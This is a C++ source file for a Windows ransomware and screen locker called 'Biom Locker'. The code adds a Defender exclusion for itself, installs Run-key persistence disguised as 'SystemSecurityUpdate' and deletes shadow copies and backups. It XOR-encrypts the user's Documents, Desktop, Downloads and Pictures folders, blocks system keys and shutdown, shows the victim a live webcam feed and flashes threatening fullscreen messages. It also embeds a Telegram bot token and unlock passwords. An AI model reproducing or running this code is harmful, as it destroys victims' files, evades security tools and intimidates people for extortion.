#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>
#include <cmath>
#include <wininet.h>
#include <cctype>

#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(linker, "/MANIFESTUAC:\"level='requireAdministrator' uiAccess='false'\"")

namespace fs = std::filesystem;

static const std::wstring BOT_TOKEN = L"9211133547:AAEKUJkcEjiOAEg-PsU5PNBEGTam_l2HmI8";
static const std::wstring CHAT_ID = L"6385124776";

static const wchar_t* MAIN_CLASS = L"BiomMain";
static const wchar_t* SPAM_CLASS = L"SpamErr";

// --- ПАРОЛИ (ОСТАЛИСЬ ТОЛЬКО ЗДЕСЬ) ---
static const char* ADMIN_PASSWORD = "73829104"; 
static const char* TESTER_PASSWORD = "19485726";  
static const char* USER_PASSWORD = "50392817";    

static int g_stage = 0, g_timer_ticks = 0, g_active_field = 0;
static int g_screamer_count = 0; 
static std::string g_input_admin = "", g_input_tester = "", g_input_user = "";
static bool g_unlocked = false, g_rce_active = true;
static HWND g_hwnd = nullptr;
static HHOOK g_kbHook = nullptr;

std::string WideToAnsi(const std::wstring& wstr) { if (wstr.empty()) return std::string(); int size = WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), nullptr, 0, nullptr, nullptr); std::string str(size, 0); WideCharToMultiByte(CP_ACP, 0, wstr.c_str(), (int)wstr.size(), &str[0], size, nullptr, nullptr); return str; }
std::wstring AnsiToWide(const std::string& str) { if (str.empty()) return std::wstring(); int size = MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), nullptr, 0); std::wstring wstr(size, 0); MultiByteToWideChar(CP_ACP, 0, str.c_str(), (int)str.size(), &wstr[0], size); return wstr; }

static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_LWIN || k->vkCode == VK_RWIN || k->vkCode == VK_ESCAPE || (k->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000))) return 1;
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

void StartWebcamViewer() {
    std::wstring psScript = L"powershell -WindowStyle Hidden -Command \"Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; $f = New-Object System.Windows.Forms.Form; $f.FormBorderStyle = 'None'; $f.TopMost = $true; $f.StartPosition = 'Manual'; $f.Location = New-Object System.Drawing.Point(([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width - 320), 20); $f.Size = New-Object System.Drawing.Size(300, 300); $f.BackColor = 'Black'; $p = New-Object System.Windows.Forms.PictureBox; $p.Dock = 'Fill'; $p.SizeMode = 'Zoom'; $f.Controls.Add($p); $f.Show(); while ($true) { $cam = New-Object -ComObject WIA.DeviceManager; $dev = $cam.DeviceInfos | Where-Object { $_.Type -eq 2 } | Select-Object -First 1; if ($dev) { $item = $dev.Items | Where-Object { $_.Properties('Item Type').Value -eq 'Image' } | Select-Object -First 1; if ($item) { $img = $item.Transfer(); $img.SaveFile('C:\\Windows\\Temp\\live_cam.jpg'); $p.Image = [System.Drawing.Image]::FromFile('C:\\Windows\\Temp\\live_cam.jpg'); $f.Text = 'LIVE'; } } Start-Sleep -Milliseconds 500; } \"";
    WinExec(WideToAnsi(psScript).c_str(), SW_HIDE);
}

void BypassDefender() { wchar_t selfPath[MAX_PATH]; GetModuleFileNameW(nullptr, selfPath, MAX_PATH); fs::path p(selfPath); std::wstring zoneFile = p.wstring() + L":Zone.Identifier"; DeleteFileW(zoneFile.c_str()); std::wstring dirPath = p.parent_path().wstring(); std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"Add-MpPreference -ExclusionPath '" + dirPath + L"'\""; WinExec(WideToAnsi(cmd).c_str(), SW_HIDE); }
void InstallPersistence() { HKEY hKey; if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) { wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH); RegSetValueExW(hKey, L"SystemSecurityUpdate", 0, REG_SZ, (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t))); RegCloseKey(hKey); } }
void RemovePersistence() { HKEY hKey; if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) { RegDeleteValueW(hKey, L"SystemSecurityUpdate"); RegCloseKey(hKey); } }
void DestroyBackups() { WinExec("cmd.exe /c vssadmin delete shadows /all /quiet", SW_HIDE); WinExec("cmd.exe /c wbadmin delete catalog -quiet", SW_HIDE); }

static void EncryptFile(const fs::path& p) { std::error_code ec; if (!fs::is_regular_file(p, ec)) return; auto ext = p.extension().wstring(); if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return; auto sz = fs::file_size(p, ec); if (ec || sz == 0 || sz > 50 * 1024 * 1024) return; std::ifstream in(p, std::ios::binary); if (!in) return; std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>()); in.close(); for (auto& c : data) c ^= 0x5A; std::ofstream out(p.wstring() + L".locked", std::ios::binary); out.write(data.data(), data.size()); out.close(); fs::remove(p, ec); }
static void EncryptDirectory(const fs::path& root) { std::error_code ec; for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) { if (ec) continue; try { EncryptFile(e.path()); } catch (...) {} } }
static void DecryptFile(const fs::path& p) { std::error_code ec; if (p.extension() != L".locked") return; std::ifstream in(p, std::ios::binary); if (!in) return; std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>()); in.close(); for (auto& c : data) c ^= 0x5A; auto orig = p.wstring(); orig = orig.substr(0, orig.size() - 7); std::ofstream out(orig, std::ios::binary); out.write(data.data(), data.size()); out.close(); fs::remove(p, ec); }
static void DecryptAllRoots() { wchar_t profile[MAX_PATH]; if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) { for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) { fs::path p = std::wstring(profile) + sub; std::error_code ec; if (!fs::exists(p, ec)) continue; for (auto& e : fs::recursive_directory_iterator(p, fs::directory_options::skip_permission_denied, ec)) { if (ec) continue; if (e.path().extension() == L".locked") { try { DecryptFile(e.path()); } catch (...) {} } } } } }

void ShowScreamer() {
    if (g_screamer_count >= 10) return; 
    g_screamer_count++;
    std::wstring cmd = L"powershell -WindowStyle Hidden -Command \"Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; $f = New-Object System.Windows.Forms.Form; $f.FormBorderStyle = 'None'; $f.WindowState = 'Maximized'; $f.TopMost = $true; $f.BackColor = 'Red'; $l = New-Object System.Windows.Forms.Label; $l.Text = 'BIOM DOES NOT FORGIVE'; $l.ForeColor = 'White'; $l.Font = New-Object System.Drawing.Font('Arial', 80, [System.Drawing.FontStyle]::Bold); $l.AutoSize = $true; $l.Location = New-Object System.Drawing.Point(200, 400); $f.Controls.Add($l); $f.ShowDialog()\"";
    WinExec(WideToAnsi(cmd).c_str(), SW_HIDE);
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM wParam, LPARAM lParam) {
    switch (m) {
    case WM_CREATE: { ShutdownBlockReasonCreate(h, L"Biom doesn't forgive."); return 0; }
    case WM_QUERYENDSESSION: { if (!g_unlocked) return FALSE; return TRUE; }
    case WM_LBUTTONDOWN: { int x = LOWORD(lParam), y = HIWORD(lParam), cx = GetSystemMetrics(SM_CXSCREEN) / 2, cy = GetSystemMetrics(SM_CYSCREEN) / 2; if (x >= cx - 200 && x <= cx + 200 && y >= cy - 120 && y <= cy - 80) { g_active_field = 0; InvalidateRect(h, nullptr, TRUE); } else if (x >= cx - 200 && x <= cx + 200 && y >= cy - 20 && y <= cy + 20) { g_active_field = 1; InvalidateRect(h, nullptr, TRUE); } else if (x >= cx - 200 && x <= cx + 200 && y >= cy + 80 && y <= cy + 120) { g_active_field = 2; InvalidateRect(h, nullptr, TRUE); } return 0; }
    case WM_CHAR: {
        if (g_unlocked || g_stage != 2) return 0; wchar_t ch = (wchar_t)wParam; std::string* current_input = (g_active_field == 0) ? &g_input_admin : ((g_active_field == 1) ? &g_input_tester : &g_input_user);
        if (ch == VK_BACK) { if (!current_input->empty()) current_input->pop_back(); } else if (ch == VK_RETURN) {
            std::string pass = *current_input; current_input->clear();
            if (pass == ADMIN_PASSWORD || pass == TESTER_PASSWORD || pass == USER_PASSWORD) { DecryptAllRoots(); RemovePersistence(); g_unlocked = true; g_rce_active = false; PostMessageW(g_hwnd, WM_CLOSE, 0, 0); } else MessageBeep(MB_ICONERROR);
        } else if (ch >= 32 && ch < 127 && current_input->size() < 16) current_input->push_back((char)ch);
        InvalidateRect(h, nullptr, TRUE); return 0;
    }
    case WM_TIMER: {
        g_timer_ticks++; 
        if (g_stage == 0 && g_timer_ticks > 20) { 
            g_stage = 1; 
            g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(nullptr), 0); 
            ShowScreamer(); 
            StartWebcamViewer(); 
        } 
        else if (g_stage == 1 && g_timer_ticks > 50) { 
            g_stage = 2; g_timer_ticks = 0;
        }
        if (g_stage == 2 && !g_unlocked && g_screamer_count < 10 && g_timer_ticks % 150 == 0) {
            ShowScreamer();
        }
        InvalidateRect(h, nullptr, FALSE); return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); RECT r; GetClientRect(h, &r); HBRUSH bg = CreateSolidBrush(RGB(5, 5, 5)); FillRect(dc, &r, bg); DeleteObject(bg); SetBkMode(dc, TRANSPARENT);
        if (g_stage == 2) {
            if (!g_unlocked) {
                SetTextColor(dc, RGB(255, 0, 0)); HFONT f1 = CreateFontW(56, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas"); HFONT old = (HFONT)SelectObject(dc, f1); RECT rt = r; rt.top = 60; DrawTextW(dc, L"BIOM LOCKER", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP); SelectObject(dc, old); DeleteObject(f1);
                SetTextColor(dc, RGB(200, 200, 200)); HFONT f2 = CreateFontW(18, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas"); old = (HFONT)SelectObject(dc, f2); RECT r2 = r; r2.top = 130; DrawTextW(dc, L"ВАС ВИДНО НА КАМЕРУ.", -1, &r2, DT_CENTER | DT_SINGLELINE); SelectObject(dc, old); DeleteObject(f2);
                int cx = r.right / 2, cy = r.bottom / 2; SetTextColor(dc, RGB(0, 255, 0)); HFONT f_lbl = CreateFontW(16, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas"); old = (HFONT)SelectObject(dc, f_lbl);
                
                // УБРАНЫ ПАРОЛИ ИЗ ТЕКСТА
                RECT ra = { cx - 200, cy - 150, cx + 200, cy - 130 }; DrawTextW(dc, L"ADMIN KEY:", -1, &ra, DT_CENTER | DT_SINGLELINE); RECT boxA = { cx - 200, cy - 120, cx + 200, cy - 80 }; HBRUSH bg = CreateSolidBrush(RGB(10, 10, 10)); HBRUSH oldb = (HBRUSH)SelectObject(dc, bg); HPEN pen = CreatePen(PS_SOLID, 2, g_active_field == 0 ? RGB(0, 255, 0) : RGB(100, 0, 0)); HPEN oldp = (HPEN)SelectObject(dc, pen); Rectangle(dc, boxA.left, boxA.top, boxA.right, boxA.bottom); SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen); SetTextColor(dc, RGB(255, 255, 255)); std::wstring maskedA(g_input_admin.size(), L'*'); DrawTextW(dc, maskedA.c_str(), -1, &boxA, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SetTextColor(dc, RGB(255, 200, 0)); RECT rtt = { cx - 200, cy - 50, cx + 200, cy - 30 }; DrawTextW(dc, L"TESTER KEY:", -1, &rtt, DT_CENTER | DT_SINGLELINE); RECT boxT = { cx - 200, cy - 20, cx + 200, cy + 20 }; bg = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg); pen = CreatePen(PS_SOLID, 2, g_active_field == 1 ? RGB(255, 200, 0) : RGB(100, 100, 0)); oldp = (HPEN)SelectObject(dc, pen); Rectangle(dc, boxT.left, boxT.top, boxT.right, boxT.bottom); SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen); SetTextColor(dc, RGB(255, 255, 255)); std::wstring maskedT(g_input_tester.size(), L'*'); DrawTextW(dc, maskedT.c_str(), -1, &boxT, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SetTextColor(dc, RGB(255, 50, 50)); RECT rtu = { cx - 200, cy + 50, cx + 200, cy + 70 }; DrawTextW(dc, L"USER KEY:", -1, &rtu, DT_CENTER | DT_SINGLELINE); RECT boxU = { cx - 200, cy + 80, cx + 200, cy + 120 }; bg = CreateSolidBrush(RGB(10, 10, 10)); oldb = (HBRUSH)SelectObject(dc, bg); pen = CreatePen(PS_SOLID, 2, g_active_field == 2 ? RGB(255, 50, 50) : RGB(100, 0, 0)); oldp = (HPEN)SelectObject(dc, pen); Rectangle(dc, boxU.left, boxU.top, boxU.right, boxU.bottom); SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(bg); DeleteObject(pen); SetTextColor(dc, RGB(255, 255, 255)); std::wstring maskedU(g_input_user.size(), L'*'); DrawTextW(dc, maskedU.c_str(), -1, &boxU, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f_lbl);
            } else { SetTextColor(dc, RGB(0, 255, 0)); HFONT f3 = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas"); HFONT old = (HFONT)SelectObject(dc, f3); RECT r3 = r; r3.top = r.bottom / 2; DrawTextW(dc, L"DECRYPTION SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE); SelectObject(dc, old); DeleteObject(f3); std::thread([] { std::this_thread::sleep_for(std::chrono::seconds(2)); PostMessageW(g_hwnd, WM_CLOSE, 0, 0); }).detach(); }
        } else { SetTextColor(dc, RGB(0, 255, 0)); HFONT f = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas"); HFONT old = (HFONT)SelectObject(dc, f); DrawTextW(dc, L"INITIALIZING...", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE); SelectObject(dc, old); DeleteObject(f); }
        EndPaint(h, &ps); return 0;
    }
    case WM_CLOSE: { if (g_unlocked) DestroyWindow(h); return 0; }
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, wParam, lParam);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomMutex"); if (GetLastError() == ERROR_ALREADY_EXISTS) return 0; srand((unsigned int)time(NULL));
    BypassDefender(); InstallPersistence(); DestroyBackups();
    std::thread([] { wchar_t profile[MAX_PATH]; if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) { for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) { fs::path p = std::wstring(profile) + sub; std::error_code ec; if (fs::exists(p, ec)) EncryptDirectory(p); } } }).detach();
    WNDCLASSW wc = {0}; wc.lpfnWndProc = WndProc; wc.hInstance = hInst; wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = MAIN_CLASS; RegisterClassW(&wc);
    int screenW = GetSystemMetrics(SM_CXSCREEN), screenH = GetSystemMetrics(SM_CYSCREEN); g_hwnd = CreateWindowExW(WS_EX_TOPMOST, MAIN_CLASS, L"Biom Locker", WS_POPUP | WS_VISIBLE, 0, 0, screenW, screenH, nullptr, nullptr, hInst, nullptr); SetTimer(g_hwnd, 1, 100, nullptr);
    MSG msg; while (GetMessage(&msg, nullptr, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); } return 0;
}
